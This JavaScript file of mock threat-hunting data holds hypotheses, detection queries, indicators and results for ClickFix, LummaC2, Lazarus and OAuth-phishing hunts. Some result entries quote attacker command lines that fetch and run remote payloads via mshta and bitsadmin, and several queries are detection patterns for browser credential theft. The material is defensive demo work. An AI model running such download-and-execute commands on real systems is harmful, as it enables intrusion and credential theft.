// Mock Hunt Proposals + Executions
import { INTERLOCK_PROPOSAL, INTERLOCK_EXECUTION } from './interlockHunt.js';
export const HUNT_PROPOSALS = [
    {
        id: 'h001',
        proposal_id: 'THP-2026-001',
        title: 'ClickFix TA571 Cluster — PowerShell from Run Dialog Hunt',
        threat_name: 'ClickFix',
        hunt_type: 'retrospective',
        status: 'completed',
        threat_level: 'critical',
        confidence: 'high',
        lookback_days: 30,
        triggering_intel_id: 'i001',
        tc_id: 'TC-2026-CLICKFIX-001',
        hypothesis: 'Threat actors using the ClickFix technique have caused PowerShell to be executed as a child of explorer.exe via the Windows Run dialog (Win+R) within the last 30 days in our environment. At least one such execution will show encoded commands (-EncodedCommand) downloading or executing remote payloads.',
        executive_summary: 'ClickFix is now the #1 initial access technique per Microsoft (47% of 2025 attacks). Our environment has Entra ID identity signals and CrowdStrike telemetry from ~200 endpoints. This retrospective hunt validates whether any ClickFix executions occurred that may not have been detected by existing rules, particularly fileless variants.',
        target_scope: {
            assets: 'All Windows endpoints with CrowdStrike Falcon', timeframe: '30-day lookback', sectors: 'All'
        },
        mitre_techniques: ['T1204.004', 'T1059.001', 'T1218.005'],
        trailheads: [
            {
                id: 'TH-1.1', title: 'Explorer-Spawned PowerShell', domain: 'endpoint', data_source: 'CrowdStrike Falcon',
                query: 'ParentImageFileName = "explorer.exe" AND FileName = "powershell.exe" AND CommandLine CONTAINS "-EncodedCommand"',
                mitre: 'T1059.001', rationale: 'ClickFix Run-dialog execution creates explorer.exe → powershell.exe with encoded command.',
                false_positives: 'Group Policy scripts, some IT tooling'
            },
            {
                id: 'TH-1.2', title: 'Mshta Spawning Bitsadmin/WScript', domain: 'endpoint', data_source: 'CrowdStrike Falcon',
                query: 'ParentImageFileName = "mshta.exe" AND FileName IN ("bitsadmin.exe", "wscript.exe", "timeout.exe")',
                mitre: 'T1218.005', rationale: 'Phantom Meet cluster pattern: mshta.exe downloads remote HTA then spawns bitsadmin for stage-2.',
                false_positives: 'Very rare — mshta spawning these binaries is highly anomalous'
            },
            {
                id: 'TH-1.3', title: 'Run Dialog Registry Artifact Hunt', domain: 'endpoint', data_source: 'CrowdStrike Falcon',
                query: 'RegistryPath CONTAINS "RunMRU" AND RegistryValue CONTAINS ("powershell", "mshta", "wscript", "curl", "rundll32")',
                mitre: 'T1204.004', rationale: 'HKCU RunMRU records commands entered in Run dialog — forensic artifact of ClickFix execution.',
                false_positives: 'Legitimate IT use of Run dialog with these tools'
            },
        ],
        expected_artifacts: {
            files: ['%APPDATA%\\Temp\\*.exe', '%PUBLIC%\\default.hta', 'gehoas.log'],
            processes: ['explorer.exe → powershell.exe', 'mshta.exe → bitsadmin.exe'],
            network: ['95.182.97.58', 'github-scanner.com', 'hypudyk.shop'],
            hashes: ['9701fec71e5bbec912f69c8ed63ffb6dba21b9cca7e67da5d60a72139c1795d1']
        },
        false_positive_guidance: 'Group Policy PowerShell scripts may appear as explorer-spawned PowerShell. Validate by checking if command is encoded and if destination URL is external.',
        atomic_tests: ['Invoke-AtomicTest T1204.004 -TestNumbers 1', 'Invoke-AtomicTest T1218.005 -TestNumbers 2'],
        proposal_html: null,
        created_by: 'Kindo AI',
        created_at: '2026-03-01T10:00:00Z',
        approved_by: 'j.thompson',
        approved_at: '2026-03-01T14:00:00Z',
        execution_id: 'e001',
    },
    {
        id: 'h002',
        proposal_id: 'THP-2026-002',
        title: 'LummaC2 Infostealer — Browser Credential Access & C2 Beacon Hunt',
        threat_name: 'LummaC2',
        hunt_type: 'combined',
        status: 'completed',
        threat_level: 'critical',
        confidence: 'high',
        lookback_days: 30,
        triggering_intel_id: 'i004',
        tc_id: 'CTI-LUMMA-Q1-2026',
        hypothesis: 'LummaC2 infostealer activity is present in our environment through access to browser credential stores and/or outbound C2 communications to known Lumma infrastructure. Given the widespread ClickFix campaigns delivering LummaC2 in Q1 2026, we assess moderate-to-high probability of exposure.',
        executive_summary: 'LummaC2 access to browser credential stores represents an existential threat to corporate authentication. If any credential data was exfiltrated, all affected accounts must be considered fully compromised and rotated immediately.',
        target_scope: { assets: 'All Windows endpoints (CrowdStrike)', timeframe: '30 days', sectors: 'Finance, Sales, Executive' },
        mitre_techniques: ['T1555.003', 'T1539', 'T1071.001'],
        trailheads: [
            {
                id: 'TH-2.1', title: 'Chrome/Firefox Credential Directory Access', domain: 'endpoint', data_source: 'CrowdStrike Falcon',
                query: 'FilePath CONTAINS ("\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data", "\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles") AND ProcessName != ("chrome.exe", "firefox.exe")',
                mitre: 'T1555.003', rationale: 'LummaC2 reads browser credential databases from unexpected processes.',
                false_positives: 'Backup software, browser sync tools'
            },
            {
                id: 'TH-2.2', title: 'Lumma C2 Domain/IP Connections', domain: 'network', data_source: 'CrowdStrike Falcon',
                query: 'RemoteDomain IN ("hypudyk.shop", "eemmbryequo.shop") OR RemoteIP IN ("45.12.54.200")',
                mitre: 'T1071.001', rationale: 'Known LummaC2 C2 infrastructure from CTI.',
                false_positives: 'None — these are confirmed malicious indicators'
            },
        ],
        expected_artifacts: { files: [], processes: [], network: ['hypudyk.shop', 'eemmbryequo.shop'], hashes: ['d9ab6cfa60cc75785e31ca9b5a31dae1c33022bdb90cb382ef3ca823c627590d'] },
        false_positive_guidance: 'Browser telemetry access by security tools (CrowdStrike itself, AV) should be excluded from TH-2.1.',
        atomic_tests: ['Invoke-AtomicTest T1555.003 -TestNumbers 1'],
        proposal_html: null,
        created_by: 'Kindo AI',
        created_at: '2026-03-02T09:00:00Z',
        approved_by: 'a.rodriguez',
        approved_at: '2026-03-02T11:00:00Z',
        execution_id: 'e002',
    },
    INTERLOCK_PROPOSAL,
    {
        id: 'h004',
        proposal_id: 'THP-2026-004',
        title: 'Lazarus Group BeaverTail — npm Package Execution Hunt',
        threat_name: 'Lazarus Group (BeaverTail)',
        hunt_type: 'retrospective',
        status: 'proposed',
        threat_level: 'high',
        confidence: 'medium',
        lookback_days: 60,
        triggering_intel_id: 'i003',
        tc_id: 'TC-LAZARUS-BEAVERTAIL-2026',
        hypothesis: 'Lazarus Group BeaverTail deployment may have occurred on developer endpoints where npm/Node.js is installed. The malicious npm packages use run.vbs to check for Windows 11 Build ≥22000 before deploying the infostealer.',
        executive_summary: 'Lazarus Group is specifically targeting developers. Given the presence of developer workstations (WKS-DEV-009) in our environment, a retrospective hunt over 60 days is warranted.',
        target_scope: { assets: 'Developer workstations, CI/CD systems', timeframe: '60 days', sectors: 'Engineering' },
        mitre_techniques: ['T1204.002', 'T1547.001', 'T1071.001'],
        trailheads: [
            {
                id: 'TH-4.1', title: 'npm-Executed VBScript', domain: 'endpoint', data_source: 'CrowdStrike Falcon',
                query: 'ParentProcessName CONTAINS "node.exe" AND ChildProcessName = "wscript.exe" AND CommandLine CONTAINS "run.vbs"',
                mitre: 'T1204.002', rationale: 'BeaverTail deployment pattern: npm start → node.exe → run.vbs checks Windows version.',
                false_positives: 'Legitimate npm packages using native modules — review parent package.json'
            },
        ],
        expected_artifacts: { files: ['%USERPROFILE%\\.pyp\\pythonw.exe', 'drvUpdate.exe'], processes: ['node.exe → wscript.exe'], network: ['45.159.248.110'], hashes: ['b52e105bd040bda6639e958f7d9e3090'] },
        false_positive_guidance: 'Node.js applications can legitimately spawn child processes. Focus on wscript.exe spawning specifically.',
        atomic_tests: [],
        proposal_html: null,
        created_by: 'Kindo AI',
        created_at: '2026-03-08T10:00:00Z',
        approved_by: null,
        approved_at: null,
        execution_id: null,
    },
    {
        id: 'h005',
        proposal_id: 'THP-2026-005',
        title: 'OAuth Consent Phishing — Anomalous App Permissions Hunt',
        threat_name: 'OAuth Consent Phishing',
        hunt_type: 'retrospective',
        status: 'rejected',
        threat_level: 'medium',
        confidence: 'low',
        lookback_days: 90,
        triggering_intel_id: 'i008',
        tc_id: 'CTI-OAUTH-CONSENT-2026',
        hypothesis: 'Third-party OAuth applications may have been granted excessive Graph API permissions through consent phishing in the last 90 days.',
        executive_summary: 'Hunt to identify potentially malicious OAuth app consents across Entra ID. Lower confidence as this technique requires analyst review of app registrations rather than automated detection.',
        target_scope: { assets: 'Entra ID tenant', timeframe: '90 days', sectors: 'All' },
        mitre_techniques: ['T1550.001', 'T1098'],
        trailheads: [
            {
                id: 'TH-5.1', title: 'High-Permission OAuth Grants', domain: 'identity', data_source: 'Azure AD',
                query: 'EntraID.AuditLog WHERE ActivityType = "Consent to application" AND Scope CONTAINS ("Mail.Read", "Files.Read.All", "Directory.Read.All")',
                mitre: 'T1550.001', rationale: 'Malicious OAuth apps request high-value permissions like mail and file access.',
                false_positives: 'Legitimate SaaS integrations — validate against IT-approved app list'
            },
        ],
        expected_artifacts: { files: [], processes: [], network: [], hashes: [] },
        false_positive_guidance: 'Most results will be legitimate integrations. Cross-reference against IT-approved application list.',
        atomic_tests: [],
        proposal_html: null,
        created_by: 'Kindo AI',
        created_at: '2026-02-25T11:00:00Z',
        approved_by: null,
        approved_at: null,
        execution_id: null,
    },
];

// Hunt Execution Results
export const HUNT_EXECUTIONS = [
    {
        id: 'e001',
        execution_id: 'HEX-2026-001',
        proposal_id: 'h001',
        status: 'completed',
        executed_by: 'j.thompson',
        started_at: '2026-03-01T15:00:00Z',
        completed_at: '2026-03-01T16:22:00Z',
        trailhead_results: [
            {
                trailhead_id: 'TH-1.1', status: 'confirmed_hit', hits: 3,
                affected_hosts: ['LAPTOP-FINANCE-04', 'WKS-HR-022', 'WKS-DEV-009'],
                hit_details: [
                    { timestamp: '2026-02-14T09:22:00Z', host: 'LAPTOP-FINANCE-04', process: 'explorer.exe → powershell.exe -EncodedCommand JABJ...', user: 'sarah.chen@corp.local' },
                    { timestamp: '2026-02-19T16:00:00Z', host: 'WKS-HR-022', process: 'explorer.exe → mshta.exe http://81.90.29.64/stage.hta', user: 'tom.harris@corp.local' },
                    { timestamp: '2026-02-26T11:44:00Z', host: 'WKS-DEV-009', process: 'explorer.exe → powershell.exe -EncodedCommand SYCS...', user: 'david.kim@corp.local' },
                ],
                notes: 'All 3 confirmed hits correlate to existing active alerts (a002, a007, a014). No new hosts identified by this trailhead.'
            },
            {
                trailhead_id: 'TH-1.2', status: 'confirmed_hit', hits: 1,
                affected_hosts: ['WKS-HR-022'],
                hit_details: [
                    { timestamp: '2026-02-19T16:02:00Z', host: 'WKS-HR-022', process: 'mshta.exe → bitsadmin.exe /transfer job1 http://81.90.29.64/payload.exe', user: 'tom.harris@corp.local' },
                ],
                notes: 'Confirms existing alert a007. bitsadmin download of stage-2 payload confirmed.'
            },
            {
                trailhead_id: 'TH-1.3', status: 'investigate', hits: 7,
                affected_hosts: ['LAPTOP-FINANCE-04', 'WKS-HR-022', 'WKS-DEV-009', 'WKS-OPS-055'],
                hit_details: [],
                notes: '7 RunMRU entries containing PowerShell or mshta across 4 hosts. Analyst review required to distinguish from legitimate admin use.'
            },
        ],
        total_hits: 11, confirmed_hits: 2, investigate_count: 1, no_hits_count: 0, unavailable_count: 0,
        affected_hosts: ['LAPTOP-FINANCE-04', 'WKS-HR-022', 'WKS-DEV-009', 'WKS-OPS-055'],
        executive_summary: 'Hunt confirmed ClickFix activity on 3 hosts through 2 active trailheads. All confirmed hits correlate to existing alerts (a002, a007, a014). TH-1.3 identified 7 additional RunMRU artifacts across 4 hosts requiring analyst review — potential unreported ClickFix activity on WKS-OPS-055.',
        priority_findings: 'WKS-OPS-055 RunMRU entry for PowerShell-EncodedCommand not linked to an existing alert — possible missed detection.',
        recommendations: [
            { action: 'Create alert for WKS-OPS-055 RunMRU finding', priority: 1 },
            { action: 'Review and tune explorer→powershell detection rule', priority: 2 },
        ],
        results_html: null,
        created_alerts: [],
    },
    {
        id: 'e002',
        execution_id: 'HEX-2026-002',
        proposal_id: 'h002',
        status: 'completed',
        executed_by: 'a.rodriguez',
        started_at: '2026-03-02T12:00:00Z',
        completed_at: '2026-03-02T13:15:00Z',
        trailhead_results: [
            {
                trailhead_id: 'TH-2.1', status: 'confirmed_hit', hits: 2,
                affected_hosts: ['WKS-SALES-118'],
                hit_details: [
                    { timestamp: '2026-02-21T10:14:00Z', host: 'WKS-SALES-118', process: 'Unknown_PE → Chrome Login Data read', user: 'amy.davidson@corp.local' },
                ],
                notes: 'LummaC2 accessed Chrome credential store on WKS-SALES-118. Aligns with alert a009 — credential breach confirmed.'
            },
            {
                trailhead_id: 'TH-2.2', status: 'confirmed_hit', hits: 4,
                affected_hosts: ['WKS-SALES-118'],
                hit_details: [
                    { timestamp: '2026-02-21T10:16:00Z', host: 'WKS-SALES-118', process: 'process.exe', remoteIp: '45.12.54.200', remotePort: 443 },
                ],
                notes: 'Confirmed outbound connections to known LummaC2 C2 (45.12.54.200). 4 connection events over 47 minutes.'
            },
        ],
        total_hits: 6, confirmed_hits: 2, investigate_count: 0, no_hits_count: 0, unavailable_count: 0,
        affected_hosts: ['WKS-SALES-118'],
        executive_summary: 'LummaC2 activity confirmed and contained to WKS-SALES-118 only. Credential exfiltration via browser credential stores is confirmed. No other hosts showed LummaC2 indicators. Credential rotation for amy.davidson and all services accessed from this host is required.',
        priority_findings: 'Chrome credential database accessed by LummaC2 process. All credentials saved in Chrome on WKS-SALES-118 must be considered compromised.',
        recommendations: [
            { action: 'Rotate all credentials associated with amy.davidson@corp.local', priority: 1 },
            { action: 'Review all SaaS access logs for amy.davidson for anomalous activity', priority: 2 },
            { action: 'Block LummaC2 C2 IPs and domains at perimeter', priority: 3 },
        ],
        results_html: null,
        created_alerts: ['a009'],
    },
    INTERLOCK_EXECUTION,
];
